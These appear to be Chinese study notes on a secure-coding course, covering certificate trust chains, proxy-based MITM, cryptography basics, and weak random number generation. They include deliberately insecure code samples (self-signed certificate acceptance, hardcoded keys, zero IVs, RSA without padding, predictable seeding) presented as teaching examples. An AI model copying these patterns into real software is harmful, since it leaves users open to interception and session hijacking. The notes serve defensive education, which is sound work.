> [!warning] 为什么这个漏洞特别危险
> 原文 p73：**"由于近些年供应链污染攻击盛行，一旦黑客入侵软件厂商代码库或者污染了具有广泛应用的开源项目，就会造成巨大的安全威胁。"**
> 代码评审（Code Review）在面对这种漏洞时是**完全失效**的——评审者看到的和编译器看到的不是同一份代码。

#### 总结与思考题（p73-p74）

**编码知识要点回顾**：
- **ASCII** 占位 1 个字节，共 8 bit，能够描述 **128** 个字符，适用于英文场景；
- **GB2312 与 GBK** 占位 2 个字节，共 16 bit，用于中文场景，**GBK 是 GB2312 的扩展**；
- **Unicode 与 UTF-8** 用于描述全球各国文字，**UTF-8 具有变长的特征**。

**两个实战案例的定性回顾**：
1. **宽字节注入问题**——根源在于数据与命令的结合，直接导火索是字符处理函数考虑不全，对于编码转换场景未经过严密处理，产生了编码绕过的后果；
2. **Unicode 字符序列问题**（CVE-2021-42574）——根源是 **IDE 在渲染 Unicode 编码过程中进行了控制字符解析**，造成**开发人员理解代码错误**，引入后门或其他安全威胁。

> [!note] 工程建议（原文 p74）
> 编码引入的安全问题**逻辑晦涩、不易被发现**。因此：① 深刻理解编码的作用以及程序内部执行过程的编码逻辑；② 考虑到编码引入的安全问题相对隐蔽，**可以考虑在项目中引入优秀的 SAST 工具**，协助发现和定位编码层的安全问题。

> [!question] 思考题（原文）
> 除了这一讲中我们提到的两种编码漏洞，还有一种**同形字符编码漏洞**，CVE-ID 是 **`CVE-2021-42694`**，你可以自己完成漏洞追踪及分析吗？

---

### 08 数字证书：攻击者可以伪造证书吗？（p76）

> [!tip] 本讲定位
> 开篇用 **DNS 污染**引入：网关 DNS 被黑客入侵后把 `www.baidu.com` 指向恶意站点，用户访问错误站点。
> **核心问题：我们该如何判断正在访问的站点的真实性？** 答案就是**互联网证书体系**，而证书体系的有效性**依赖于信任链**。

#### 什么是数字证书（p77）

- 全称 **数字证书**，是一种**基于公钥认证体系的电子文件**，用于**证明公钥持有者的身份**
- **证书中一般包含三类信息**：
  1. **公钥信息**；
  2. **拥有者身份信息**；
  3. **数字证书认证机构对该文件的数字签名**
- 证书持有者通过该文件向系统或其他用户**证明身份**，从而获得对方信任并授权使用某些敏感服务
- **查看系统预置根证书（Mac）**：`launchpad -> 其他 -> 钥匙串访问 -> 系统根证书`

> [!note] 核心结论（p78）
> **证书的本质就是对公钥施加数字签名**——认证机构用自己的私钥对需要认证的人或组织的公钥施加数字签名并生成证书。

#### CA 证书颁发机构（p78-p79）

**CA（Certificate Authority）** 是证书的签发机构，是**公钥基础设施的核心**，负责**签发证书、认证证书、管理证书**。

**服务商如何获得证书（三步）**：

| 步 | 内容 |
|---|---|
| 1 | 服务商先向 CA **提出申请**（这一流程往往是**线下的商务流程**，主要任务是确认现实生活中各种资料） |
| 2 | CA **确认服务商的身份**，若通过审核则为服务商**颁发公钥**，并将**公钥信息与用户身份信息绑定** |
| 3 | CA 为绑定身份的公钥信息进行**签名**，签名结果即是证书，返还给申请者 |

> [!warning] 反直觉结论
> 原文明确指出："根据这个证书颁发流程，我们可以发现 **CA 也是拥有证书申请者的公钥以及私钥的**。"
> （注：此处按原文表述记录。标准 PKI 实践中 CA 只接触公钥，私钥应由申请者自己生成并保管——**原文此处表述与主流实践不一致，如实标注**。）

**公众用户如何信任**：
- 对于 **CA**：用户可以通过**验证 CA 的签名**来证明它的合法性（签名的验证过程实际上是**使用公钥对私钥加密的数据段进行解密**的过程）；
- 对于 **服务商**：用户可以选择使用 **CA 的公钥对服务商证书进行签名验证**，一旦验证通过，即证明了证书的有效性。

#### 根证书（p79）

**引入动机**："鸡生蛋，蛋生鸡"问题——**用户是如何验证 CA 签名的呢？**

| 属性 | 内容 |
|---|---|
| 定义 | 属于"**根证书颁发机构**"的公钥证书，在公钥基础设施体系中，它是**信任链的起点**，是**一切安全信任的基石** |
| 来源 | 通常来自**公认可靠的政府机关、证书颁发机构以及非营利性组织** |
| 部署方式 | 在互联网领域获得广泛认可，**通常被预先安装在操作系统、浏览器等软件中** |
| 有效期 | 由于根证书的颁发和部署流程都非常复杂耗时（需要**行政人员及机构法人身份的核准**），**一张根证书有效期可以长达 20 年以上** |
| 企业场景 | 一些大企业会在内部电脑安装**企业自签的根证书**，以支持内部网络的企业级软件；但由于这些证书未被广泛认可，**只在企业内部应用环境可用** |

#### 信任链（p79-p80）

**为什么需要中间证书**：由于终端直接面向用户的服务商数量巨大，根证书签发的效率又比较低，如果只有数量有限的根证书机构签发证书，将会严重影响证书授权数量。为了解决这一问题，**中间商**的身份被引入进来。

| 概念 | 说明 |
|---|---|
| **中介证书** | 中间商持有**根证书机构签发的中介证书**，就有权给服务商授权证书 |
| **终端实体证书** | 服务商获得的证书 |
| **认证路径验证算法** | 互联网用户访问网站时，浏览器执行该算法，使用网站所提供的电子证书去**对应系统预安装的根证书**，通过验证两者是否匹配来判断**从根证书到终端节点的路径是否为一条有效的信任链** |

> [!info] 建议复习原书图表：第 80 页 - 信任链树状结构图
> 一句话概括：该图把证书体系画成以**根证书为顶层**的树状结构（根证书 → 中级证书 → 终端实体证书）；
> 核心结论是**信任是可以沿链"继承并传导"的**——终端证书的合法性不来自它自身，而来自"能否回溯到一棵被预置信任的根"。

#### 证书信任链的不正确回溯（p81-p82）

**问题定义**：在 coding 过程中，当需要对证书进行验证时，**直接调用证书验证函数获取验证结果，却没有对证书信任链进行有效地回溯**，这可能导致**错误的信任关系**的产生。

**为什么必须回溯完整链**：从证书验证过程获取的信任是**从信任链中继承**下来的，而信任链的终点是一个**可信的机构实体**。这条链会经过多个实体，每个实体为链中的下一个实体做担保；**信任链的起点就是终端用户访问的目标**。
**只检查第一层信任链是不够的，需要对完整的信任链进行检查。**

**导致信任链断裂的四种场景（高频考点）**：

| # | 场景 |
|---|---|
| 1 | 信任链中**任意一个非根节点的证书是自签发的（self-signed）** |
| 2 | **没有完成整个信任链中每个节点的检查** |
| 3 | 信任链中的某个节点证书**缺失一些基础信息或者额外的重要扩展信息** |
| 4 | 信任链中**上层节点证书失效或者被攻击者窃取** |

**错误示例代码（原文标注为"从网络上 copy-paste 的一段代码"）**：

```c
...
cert = ssl_get_peer_certificate(ssl);
if( cert && host )
   foo = ssl_get_verify_result(ssl);
if( X509_V_OK == foo || X509_V_ERR_SELF_SIGNED_CERT_IN_CHAIN == foo)
   return 0;
...
```

> [!warning] 这段代码的致命问题
> 它在 `X509_V_ERR_SELF_SIGNED_CERT_IN_CHAIN`（**链中存在自签名证书**）时**也返回 0（通过）**。
> 后果：这段代码**允许了自签名证书的使用**，因此**并未构建有效的信任链**，可能引发 **DNS 污染**或**中间人攻击**等安全风险。
> 原文定性："主要是由于**对证书验证过程理解不深刻**导致的。代码作者直接使用了网络上的代码片段而没有仔细检查逻辑。"

#### 案例实战（p82-p87）

###### Let's Encrypt 与证书生态（p82-p84）

**观察 MiTuan 站点证书**：
1. 浏览器访问 MiTuan 主页，地址栏左侧有**小锁标志** —— 意味着该用户与该站点的**通信受到保护，通信数据对于第三方是不可见的**；
2. 点击小锁进入安全页，可以看到**目前的证书是有效的**；
3. 选择"证书有效"选项打开证书信息，可以看到完整的信任链。

**mituan.zone 的实际信任链（原文给出的三层结构）**：

| 层级 | 证书 | 说明 |
|---|---|---|
| 终端实体证书 | `mituan.zone` 的证书 | 由 **Let's Encrypt** 签发 |
| 中级证书 | **R3** 证书 | R3 所处的节点是一个**中级证书颁发机构**，R3 证书由 **ISRG 根证书**签发 |
| 根证书 | **ISRG 根证书** | 属于 **Internet Security Research Group**，该机构是一个**根证书颁发机构** |

**关于 Let's Encrypt**：
- 一个**非营利性**的数字证书认证机构；
- 旨在以**自动化流程代替手动创建和安装证书**；
- 可以为网站提供**免费的传输层安全协议（TLS）证书**；
- 由 **ISRG（互联网安全研究小组）** 提供服务支撑。

**为什么 Let's Encrypt 签发的证书能被识别为安全（交叉签名机制）**：
在技术实现上，Let's Encrypt 有一个**由 IdenTrust 签名的根证书**，该根证书**在签署了两个子证书后离线储存**，两个子证书分别用于**签发请求**和**本地备份**。而 **IdenTrust 的 CA 根证书已经被广泛地预置在大部分浏览器中**，因此 Let's Encrypt 签发的证书可以直接被识别，**用户甚至不需要在本地存放 ISRG 的根证书**。

> [!warning] 原文笔误
> 第 84 页原文写作 "Let's Encrypt 有一个由 **IdenTru中间人攻击（MITM）st** 签名的根证书" —— 明显是排版错误，**应为 "IdenTrust"**。如实标注。

###### 中间人攻击（MITM）实战（p84-p87）

**场景**：无论是开发中调试，还是安全项目中的模拟渗透，都需要调试 Web 应用的网络交互过程，这种调试工作一般通过 **Proxy 工具**完成。**但当 TLS 证书存在时，事情会出现新变化。**

**实验**：以 `mituan.zone` 为例，希望在本地 proxy 工具中调试登录过程。

| 步 | 现象 |
|---|---|
| 1 | 使用 Mac OS 上的 **Charles（Web Debugging Proxy）** 应用，打开 Charles 并启动代理流量捕获 |
| 2 | **并没有成功获取到 mituan.zone 的通信内容**，得到的是一个失败说明——**由于证书问题导致客户端 SSL 握手失败** |
| 3 | 失败说明中的"客户端"就是访问 mituan.zone 的浏览器；错误为 **`certificate_unknown(46)`** |

**原理剖析（关键问答）**：

> [!question] 浏览器所说的"不可信"指的是谁？
> 要知道浏览器可在我们自己手里，要不要信任对方还不是我们说了算？——**浏览器所说的证书不可信，指的就是 Charles 的证书。**

**Charles 的技术实现原理**：Charles 会**自己启动一个 Proxy**，然后将 Browser 的访问流量**导向 Proxy**，最后再从 **Proxy 中将流量发到目标站点**，通过这样的方式实现对于通信内容的捕获。

**解决步骤**：将 **Charles 的证书加载到系统内并设置信任** → 完成 Charles 的证书信任设置后，再次尝试捕获通信内容 → **已经能够对 TLS 加密的 HTTP 请求进行内容分析**。

> [!note] 关键结论
> 原文 p87：**"这一过程在安全领域我们就称为——中间人攻击。"**
> MITM 之所以成立，是因为**客户端信任了攻击者植入的根证书**——再次印证"信任链的终点决定一切"。

#### 总结与思考题（p87-p88）

**核心脉络**：互联网早期流传"在互联网上，没人知道你是一条狗"——背后意味着**互联网身份的不可信**，这在匿名社交上有优势，但在**互联网商业服务领域却不可接受**。终端用户需要一种方式确定访问的目标主体是真正的服务商，而不是骗子伪造的站点。

| 角色 | 定位 |
|---|---|
| **数字证书** | 基于公钥认证体系的电子文件，包含服务商的身份信息、公钥信息以及数字签名 |
| **CA** | **流程层面**的核心 |
| **根证书** | **技术层面**的核心——通过信任链的层层传导，完成整个互联网信任体系的搭建 |

> [!question] 思考题（原文）
> 你可以尝试通过 **OpenSSL** 来生成自己的 root CA 以及签发证书吗？

> [!note] 留言精华：三个高频疑问（读者 peter 提问，作者回复，p89）
> 1. **"我准备做一个网站，必须要证书吗？"** → 作者：**"当然啦，没有证书的话，用户访问时会被嗅探等各种方式窃取账户信息。"**
> 2. **"数字签名用什么加密算法？"** → 作者：**"数字签名用非对称密钥算法，可选的有很多，RSA 什么的，实际应用可以用 OpenSSL 库什么的。"**
> 3. **"访问一个新网站，什么时候检查证书？每次访问都需要检查吗？"** → 作者：**"刚开始访问就会检查，DNS 请求之后检查，因为 DNS 是寻址，证书是绑在服务器上的，要先寻址到服务器才行；每次访问都要检查。"**

> [!note] 留言补充（读者 leslie，作者认同，p89）
> "其实有时所说的不可信不一定是证书本身不可信，而是**中间环节的 proxy 的问题**。随着软件架构越来越复杂，漏洞也是从前到后，我们要了解**整条链条用了什么**才可能去预判问题可能出现在哪儿。"
> 作者补充：**"现在很多软件更新并非所有环节都验证证书，安全缺失环节客观存在且有风险。"**
> 作者还提醒：**"现在很多终端应用（非 Web）没有证书保护"**。

---

### 09 密码算法问题：数学知识如何提高代码可靠性？（p91）

> [!tip] 本讲定位
> 开篇用**温州话**（以及二战美军使用的**纳瓦霍语**）做引子：用"难懂的语言"当加密方案在特定历史条件下可行，但**在算法选择上并不明智**——因为**语言是可以翻译的**，一旦受众变大就失去保密效果。
> 这类方案属于**古典密码学**；现代密码学的安全性**已经不再依赖密码算法的保密性**。
> 本讲是第二篇中数学密度最高的一讲，两大部分：**数学层面的密码安全风险** + **工程实践中的密码安全风险**。

#### 数学层面的密码安全风险（p92）

###### 古典密码学（p92-p94）

**定义**：古典密码学主要使用**替换式密码**或**移项式密码**。尽管由于安全性不足现已逐渐退出实际应用，但从它开始了解密码学发展历程，可以帮助理解更深层的密码学原理。

###### 凯撒密码（p92）

- 一种广为人知的加密技术，是一种**替换式密码**
- 加密逻辑：明文中的字母**按照固定偏移向后取值**，结果即为密文；反之即是解密过程

```text
明文字母表：ABCDEFGHIJKLMNOPQRSTUVWXYZ
密文字母表：DEFGHIJKLMNOPQRSTUVWXYZABC
```

**数学表示**：

$$Res\\_Enc = (plain\\_text + n) \bmod 26$$

$$Res\\_Dec = (cipher\\_text - n) \bmod 26$$

其中 $n$ 代表偏移量。

> [!note] 历史事实（原文给出的惊人数据）
> 如此简单的加解密逻辑，在目前的技术发展下安全性非常低。但根据现有记载，**直到公元 9 世纪，人们都没有任何技术能够破解这种最基本、最简单的替换密码**——要知道**凯撒生活在公元前 1 世纪**。

###### 维吉尼亚密码（p93-p94）

**进化思路**：凯撒密码是一种经典的**单字母替代式密码**，强化方案是让**字母的替代逻辑更加复杂** → 进阶形态变成**多字母替代式密码**，历史上称为**维吉尼亚密码**。

**运算逻辑**：
1. 生成一个**二维矩阵 Matrix**（26×26，每行是上一行左移一位）；
2. 选择一个**关键字 X**；
3. 根据**明文长度**延展 X 使其和明文一样长，取得 **Y**；
4. 根据每一位的明文以及 Y 的取值，分别匹配到 Matrix 的坐标，即可得出密文。

**示例（原文原样）**：

```text
X: WORD
plain_text: I LOVE CRYPTOGRAPHY
Y: W ORDW ORDWORDWORDW
```

```text
Matrix(W,I) = E
```

```text
cipher_text: E ZFYA QIBLHFJNOGKU
```

###### 移位式密码（p94）

**定义**：字母本身是不变的，但是传递过程中的**顺序会按照特定的定义进行改变**。

```text
plain_text: Hello World!
cipher_text: olleH !dlroW
```

更复杂的移位式密码只是在变换上更复杂，**底层逻辑不变**。

###### 现代密码学（p94-p95）

**两大领域**：**对称密钥密码学**与**非对称密钥密码学**——两者最核心区别是**加密和解密的密钥是否相同**。

| 分类 | 子类 / 特征 |
|---|---|
| **对称密钥密码学** | **分组密码**：输入使用明文的一个**区块**和密钥，输出**相同大小**的密文区块<br>**流密码**：输入中的明文可以**任意长**，经过与**密钥流**的数学操作后，输出与明文**等长**的加密流 |
| **非对称密钥密码学**（公钥密码学） | 具备**公钥和私钥**两个不同密钥，均可以参与加密与解密过程<br>**公钥加密、私钥解密** = 典型的**隐秘信息保护**流程<br>**私钥加密、公钥解密** = 典型的**签名**流程 |

**公钥密码学的最大贡献**：除加密外，就是实现了**数字签名**——互联网上的 **PKI 体系**以及 **SSL/TLS** 等网络安全机制均以此为基础构建。

**底层数学难题（高频考点）**：

| 算法 | 底层数学难题 |
|---|---|
| **RSA** | 大整数因数分解问题 |
| **DSA** | 离散对数问题 |
| **椭圆曲线密码学** | 椭圆曲线相关数学难题 |

**性能与工程折衷**：由于底层问题多涉及**模数乘法或指数运算**，公钥算法的计算复杂度**相较于对称密钥算法更高**。
为在实际应用中达到更高效率，**普遍采用的方案是外部使用公钥密码算法、内部使用对称密钥算法**——既获得公钥密码算法的优秀特性，又获得对称密码算法的高执行效率。业内一种实践方案是**信封加密**。

**前沿应用**：交互证明、零知识、区块链与安全多方计算等。

> [!info] 建议复习原书图表：第 93 页 - 维吉尼亚密码 26×26 矩阵
> 一句话概括：该图即维吉尼亚方阵——26 行每行相对上一行循环左移一位，行由关键字 Y 的字母选定、列由明文字母选定；
> 核心结论是**多字母替换的本质是"同一字母在不同位置被替换成不同字母"**，从而打破单表替换的频率特征（这也是它比凯撒密码强的唯一原因）。

#### 密码算法安全性（p95-p96）

###### 古典密码的破解方式（p95）

| 算法 | 破解方式 |
|---|---|
| **凯撒密码** | **有限的密钥个数**可通过**暴力破解**完成攻击 |
| **替代式密码** | 虽有更大的密钥数，但会被**频率分析**破解 |
| **维吉尼亚密码** | 使用多个替换防止简单的频率分析，但依然可以使用**卡西斯基试验**破解 |

**古典 vs 现代的分水岭**：现代密码学的安全性**已经不依赖于加密算法的保密性，而是基于密钥的安全性**——即使密码算法完全公开，只要攻击者无法获取密钥就无法破解密文。

###### 攻击分类（p95-p96，两套分类法）

**分类一：按攻击者获取信息的多少**

| 攻击 | 攻击者已知 |
|---|---|
| **唯密文攻击** | 只有密文 |
| **已知明文攻击** | 多个明文、密文对 |
| **选择明文攻击** | 可自选任意明文，并获得相应的密文 |
| **选择密文攻击** | 可选择任意密文，并获得相应明文 |

**分类二：按信息来源**

| 类别 | 说明 |
|---|---|
| **主信道攻击** | 上述 4 种攻击方式以及**密码算法层的分析**都归为此类 |
| **侧信道攻击** | 重点关注加密设备在执行过程**暴露的信息**，比如通过分析**加解密时间、错误码**等来进行破解 |

> [!note] 强度排序记忆
> 唯密文 < 已知明文 < 选择明文 < 选择密文（攻击者能力递增）。
> 一个"安全"的密码算法至少要能抵抗**选择明文攻击（CPA）**；现代安全标准通常要求抵抗**选择密文攻击（CCA）**。

#### 工程实践中的密码安全风险（p96-p99）

| # | 风险 | 说明 | 原文代码示例 |
|---|---|---|---|
| 1 | **硬编码密钥** | 开发者为方便将加密密钥硬编码在源码中；一旦应用系统被入侵，攻击者可轻松获得密钥，为后续入侵、提权、持久化埋下伏笔 | 见下方 C 代码 |
| 2 | **随机值重用** | 开发者将随机值固定为某一数值，使随机值发生重用，可能导致**身份伪装等中间人攻击** | 见下方 C 代码 |
| 3 | **不安全的加密算法** | 使用存在安全缺陷的加密算法，攻击方式很可能已广为人知 | 见下方 PHP 代码（DES） |
| 4 | **可预测的初始化向量（IV）** | IV 可被预测则算法安全性降低 | 见下方 Java 代码（IV 全 0） |
| 5 | **不安全的 Padding** | padding 缺失会使明文更易预测 | 见下方 Java 代码（NoPadding） |

**风险 1：硬编码密钥**

```c
int verifyAdmin( char *password)
{
   if( strcmp(password, "68af404b513073584c4b6f22b6c63e6b") )
   {
       printf("Incorrect Password!\n");
       return(0);
   }
   return(1);
}
```

**风险 2：随机值重用**（`tmp` 被固定为 `"bad"`）

```c
void encryptAndSendPassword( char *password)
{
   char *tmp = "bad";
   ...
   char *data = (unsigned char*)malloc(20);
   int para_size = strlen(tmp) + strlen(password);
   char *paragraph = (char*)malloc(para_size);
   SHA1((const unsigned char*)paragraph, para_size, (unsigned char*)data);
   ...
}
```

**风险 3：不安全的加密算法（DES）**

```php
function encryptPassword( $password )
{
   $iv_size = mcrypt_get_iv_size(MCRYPT_DS, MCRYPT_MODE_ECB);
   $iv = mcrypt_create_iv($iv_size, MCRYPT_RAND);
   $key = "This is a password encryption key";
   $encrypted_password = mcrypt_encrypt(MCRYPT_DES, $key, $password, MCRYPT_MO
   ...
}
```

> [!warning] 原文笔误
> 上述 PHP 代码中 `mcrypt_get_iv_size(MCRYPT_DS, ...)` 的常量 **`MCRYPT_DS` 应为 `MCRYPT_DES`**（与下一行 `MCRYPT_DES` 不一致）。**原文此处笔误，如实标注。**
> 另外：`$key = "This is a password encryption key"` 属于**风险 1（硬编码密钥）**与风险 3 的叠加。
> 原文结论：**DES 目前已被认为是不安全的**，实际应用中**普遍采用 AES 作为替代方案**。

###### ECB 模式 vs CBC 模式（p97-p98，高频考点）

**ECB 模式**：最简单的块密码加密模式，全称**电子密码本（Electronic codebook）模式**。ECB 在加密前根据块的大小将明文分为若干块，之后**每块使用相同的密钥单独加密**，解密同理。

| | ECB 模式 |
|---|---|
| **优势** | ① 加密逻辑非常简单；② 由于**上下文无关**，有利于**并行计算**；③ 仍然得益于上下文无关，**误差不会被传递** |
| **劣势** | ① **无法隐藏明文的模式**；② 攻击者可以**直接对明文进行主动攻击** |

> [!warning] 原文笔误
> 第 97 页原文把 ECB 全称写作 "**Eclectronic codebook**"（多了一个 `l`），正确拼写为 **Electronic codebook**。如实标注。

**CBC 模式**：全称**密码分组链接（Cipher-block chaining）模式**。每个明文块**先与前一个密文块进行异或（xor），然后再进行加密**，因此**每个密文块都依赖于它前面的所有明文块**。
**IV 的引入点**：为了保证每条消息的唯一性，**第一个明文块会直接与初始化向量进行异或**。

**数学表述**：

$$cipher\\_text_0 = IV$$

$$cipher\\_text_i = E_k\\{plain\\_text_i \oplus cipher\\_text_{i-1}\\}, \quad i \ge 1$$

**风险 4：可预测的 IV（Java 示例，IV 全 0）**：

```java
public class Cipher {
   public static void main() {
       byte[] plain_text = "Hello World!".getBytes();
       byte[] iv = {
           0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
       };
       KeyGenerator kg = KeyGenerator.getInstace("DES");
       kg.init(56);
       SecretKey key = kg.generateKey();
       Cipher cipher = Cipher.getInstace("DES/CBC/PKCS5Padding");
       IvParameterSpec ips = new IvParameterSpec(iv);
       cipher.init(Cipher.ENCRYPT_MODE, key, ips);
       // ...
   }
}
```

> [!warning] IV 不安全的两种后果（原文 p98）
> 1. 如果 CBC 模式下的 IV 发生**重复使用**、**全 0 设置**等情况，就会使**同样的明文产生同样的密文结果**；
> 2. **即使 IV 未发生重用**，对于攻击者来说密文**仍然是可预测的**，这依然会使加密算法在面对**选择明文攻击**时的安全性大大降低。
> → 可能面临**字典攻击**等安全威胁。**IV 必须由 CPRNG 生成且每次不同（且无需保密，但必须不可预测）。**

**风险 5：不安全的 Padding（Java 示例）**：

```java
public Cipher getRSACipher() {
   Cipher rsa = null;
   try {
       rsa = javax.crypto.Cipher.getInstance("RSA/NONE/NoPadding");
   }
   catch (Exception e) {
       // ...
   }
   return rsa;
}
```

**padding 的两重作用**（原文 p99）：① **补全明文**，使其满足加密算法的格式要求；② padding 机制产生作用后，**明文将更难以预测，攻击者的攻击复杂度也会相应提高**。

> [!note] 呼应第 06 讲
> 第 06 讲 RSA 低加密指数攻击之所以成功，原因之一正是**明文没有采用 padding 补齐块长度**。两处互为印证。

#### 案例实战（p99-p101）

###### 案例 1：数字签名伪造（p99-p100）

**场景 A：合同签名诈骗**
1. 攻击者准备一份正常的合同 $m$，以及一份伪造的合同 $m\\_fake$；
2. 在**不改变合同原本意义**的情况下，通过**插入逗号、空行、空格、同义词替换**等行为，生成一系列以 $m$ 和 $m\\_fake$ 为原型的**合同变体**；
3. 攻击者了解合同签署过程中使用的签名函数是 $f()$，并通过运算**在所有合同变体中找到了 $f(m) = f(m\\_fake)$**；
4. 攻击者将 $m$ 带给合作方签名；签名完成后，攻击者**将签名取下并附到 $m\\_fake$ 上**，以此"证明"合作方签署了 $m\\_fake$ 合同。

**场景 B：安装包 MD5 碰撞**
下载软件安装包最好去官网——一方面来源更可信，另一方面官网也会**披露对应安装包的 MD5 值**供用户验证。
**如果攻击者通过碰撞的方式制造出一个恶意应用程序，同时该恶意程序的 MD5 值与官方安装包一致**，就可能导致用户错误地安装恶意程序，从而被攻击者控制。

> [!note] 结论
> **数字签名也未必可信。** 目前技术的快速发展使得数字签名的伪造成为可能；虽然这种攻击方式的门槛仍然较高，但**随着算力和算法的发展，该攻击方式的实施成本会进一步降低**——这也是为什么需要不断探索**强度更高的密码算法**。

###### 案例 2：HASH 碰撞与生日攻击（p100-p101）

**生日问题的原型**："一个班级需要有多少人，才能保证每个同学的生日都不一样？"

| 碰撞概率上限 | 班级人数 |
|---|---|
| 不超过 **5%** | **7** 人 |
| **50%** | **23** 人 |

**如果按 HASH 碰撞的角度理解**：哈希值的空间范围是 **365**，只需要计算 **23 个哈希**就有 50% 的概率出现碰撞。

**数学推导（原文四步）**：

**第一步，所有人生日都不相同的概率**：

$$p(n) = 1 \cdot \left(1-\frac{1}{365}\right) \cdot \left(1-\frac{2}{365}\right) \cdots \left(1-\frac{n-1}{365}\right)$$

**第二步，泰勒公式**（在 $x$ 很小的情况下）：

$$e^x = 1 + x + \frac{x^2}{2} + \frac{x^3}{6} + \cdots \quad \Rightarrow \quad e^x \approx 1 + x$$

**第三步，代入 $p(n)$**：

$$p(n) \approx 1 \cdot e^{-1/365} \cdot e^{-2/365} \cdots e^{-(n-1)/365} = e^{-n(n-1)/730}$$

**第四步，通用化 + 从不碰撞转换为碰撞概率（$h$ 为哈希空间大小）**：

$$p(n,h) = 1 - e^{-n(n-1)/2h}$$

**反解出 $n$**：

$$n(p,h) = \sqrt{2h \cdot \ln\left(\frac{1}{1-p}\right)}$$

**代入 $p = 0.5$**：

$$n(0.5,H) = 1.1774 \cdot \sqrt{h}$$

> [!note] 关键结论（原文 p101）
> 1. **生日攻击的理念类似于"以空间换时间"的攻击方式**。HASH 计算的本质是**将近乎无限的输入映射到定长或者有限长的 hash 串**，这注定了**多对一的映射关系**，因此必然存在 $M_1$、$M_2$ 满足 $HASH(M_1) = HASH(M_2)$；
> 2. **这里探讨的 HASH 碰撞与生日攻击，没有利用任何 HASH 函数内部的实现机制**，因此这种攻击**具有通用性**；
> 3. **防御方式也相对简单——只需要增加 HASH 的长度，提高攻击者的计算成本即可**。

> [!warning] 记忆锚点：碰撞复杂度是 $\sqrt{h}$ 而不是 $h$
> $n(0.5,H) = 1.1774 \cdot \sqrt{h}$ —— 这意味着 **128 bit 的哈希只有约 64 bit 的抗碰撞强度**，256 bit 的哈希只有约 128 bit 的抗碰撞强度。
> 这也是留言中读者提到"**SHA-256 虽然有 256 位长，但它的安全强度有 128 位（$2^{128}$ 量级攻击）**"的数学依据。

#### 总结与思考题（p101-p102）

**知识脉络回顾**：
- **古典密码学**依靠**加密算法的保密性**发挥作用，诞生了以**凯撒密码、维吉尼亚密码**为首的替换式密码以及位移式密码；
- 随着算法研究深入与算力增长，**经典密码学的安全性难以得到保障**，于是诞生**现代密码学**：按**加密/解密密钥是否相同**划分为**对称**与**非对称**——**DES、AES、RC4** 是知名的对称加密算法，**RSA、椭圆曲线加密**是知名的非对称加密算法。

**Web 应用开发中面临的两类密码风险**：

| 类别 | 具体风险 |
|---|---|
| **工程化风险** | 硬编码密钥、随机值重用、使用不安全的算法、可预测的初始化向量、Padding 相关安全问题 |
| **理论层面风险** | HASH 值空间碰撞风险 |

> [!question] 思考题（原文）
> 1. 你可以尝试使用**卡西斯基试验**破解维吉尼亚密码吗？
> 2. 你可以尝试计算我们日常使用的 HASH 能够抵御多少量级的碰撞攻击吗？

> [!note] 留言补充（读者"孜孜"，作者推荐 NIST 文档，p103）
> "sha256，虽然有 256 位长，但是它的安全强度有 128 位，也就是 $2^{128}$ 的量级攻击。NIST 貌似有表来直接表示安全强度。"
> 作者回复并给出链接：`https://nvlpubs.nist.gov/nistpubs/SpecialPublications/NIST.SP.800-57pt1r4.pdf`

---

### 10 弱随机数生成器：攻击者如何预测随机数？（p104）

> [!tip] 本讲定位
> 承接第 09 讲：有了设计优秀的密码算法，就像买了一扇牢固的防盗门——**但我们还需要保管好钥匙**。防盗门的钥匙，就是密码算法使用的**密钥**，而密钥由**随机数**生成。
> 一句话：**"我们以为的随机数，往往没有那么随机。"**（原文用麻将/德州/猜拳的"选择倾向性"做引子——倾向性来自回忆、幸运数字、生日等。）
> 本讲是全书**工程测算最扎实**的一讲：把"爆破 48bit 种子"的时间从 451 天一路优化到 3.5 天，全程给出可复算的数字。

#### 随机数的三个层次（p105）

| 层次 | 定义 | 关键点 |
|---|---|---|
| **统计学意义上的伪随机数** | 对于给定的一个样本集，每个元素出现的概率大概相似；只要从人类视角看上去一组数是随机的，就符合定义 | **在给定随机样本和随机算法的情况下，能够有效地演算出随机样本的剩余部分** |
| **密码学安全的伪随机数** | 在上一层基础上做安全强化（使其不能被演算出来） | 这是 Web 开发必须使用的层级 |
| **真随机数** | 在满足前两个条件的基础上，再增加**随机样本不可重现**的条件 | 严格意义上的真随机数是**非常理想的形态**——只要给定边界条件，真随机数其实并不存在 |

> [!warning] 反直觉结论：真随机数不存在
> 原文 p105：**"无论背景辐射、物理噪音还是抛掷硬币，只要经过非常精密的观察和测量，都是可以被预测的。"**
> 但这些例子中的**实际边界条件非常复杂且极难观测**，因此我们认为它们产生的是**非常接近真随机数的伪随机数**。

**为什么随机性如此重要**：密码算法需要大量随机数的参与，**一旦随机数的生成可以被预测，任何加密算法都将失去意义**。

#### 随机数的生成（p105-p106）

| 术语 | 全称 | 说明 |
|---|---|---|
| **RNG** | random number generator | 产生随机数的方法统称 |
| **PRNG** | pseudo-random number generator | 通过**固定的、可重复的计算方法**生成；结果具有**类似真随机数的统计学特征**；本质是**重复的周期比较大的数列**，由**算法和种子值**共同作用生成 |
| **CPRNG** | cryptographic pseudo-random number generator | 进一步能够生成**密码学安全**随机数的方法 |
| **物理性随机数生成器** | — | 由**噪音、辐射等物理现象**生成，用于密码学关键设施 |

**PRNG 的内部机制（重要）**：伪随机数生成器会在**函数内部维护一个状态**，每个随机数的诞生都是从这个状态计算出来的；这个状态随着下一个随机数的生成而改变，而**第一个状态则是由种子初始化得到的**。

#### 三类开发风险（p106-p108）

###### 风险 1：无效的随机数（p106-p107）

**原因**：所使用的随机数算法不够安全——**使用了 PRNG 而没有使用 CPRNG**，或者**使用了不安全的种子值**，就可能使攻击者猜测出下一个生成的随机数。

```php
function generateSessionValue( $user ) {
   // 注释：设置种子值
   srand( $user );
   return rand();
}
```

**后果**：由于代码中所使用的**种子值每次都是不变的**，因此该函数返回的 session 值也不会发生变化，攻击者可以利用该缺陷尝试**劫持会话**。

###### 风险 2：小空间种子选择（p107）

**"优化"方案（其实是假修复）**：把种子值设成随机数值：

```php
function generateSessionValue( $user ) {
   // 注释：设置种子值
   $random_val = rand(0,9);
   srand( $random_val );
   // ...
}
```

> [!warning] 关键结论：这只是"小幅度提高了漏洞利用的复杂程度"
> 由于 `random_val` 的**取值空间过小**，将面临暴力破解攻击——**攻击者只需要执行 10 次遍历，就可以找到被生成的随机数**。
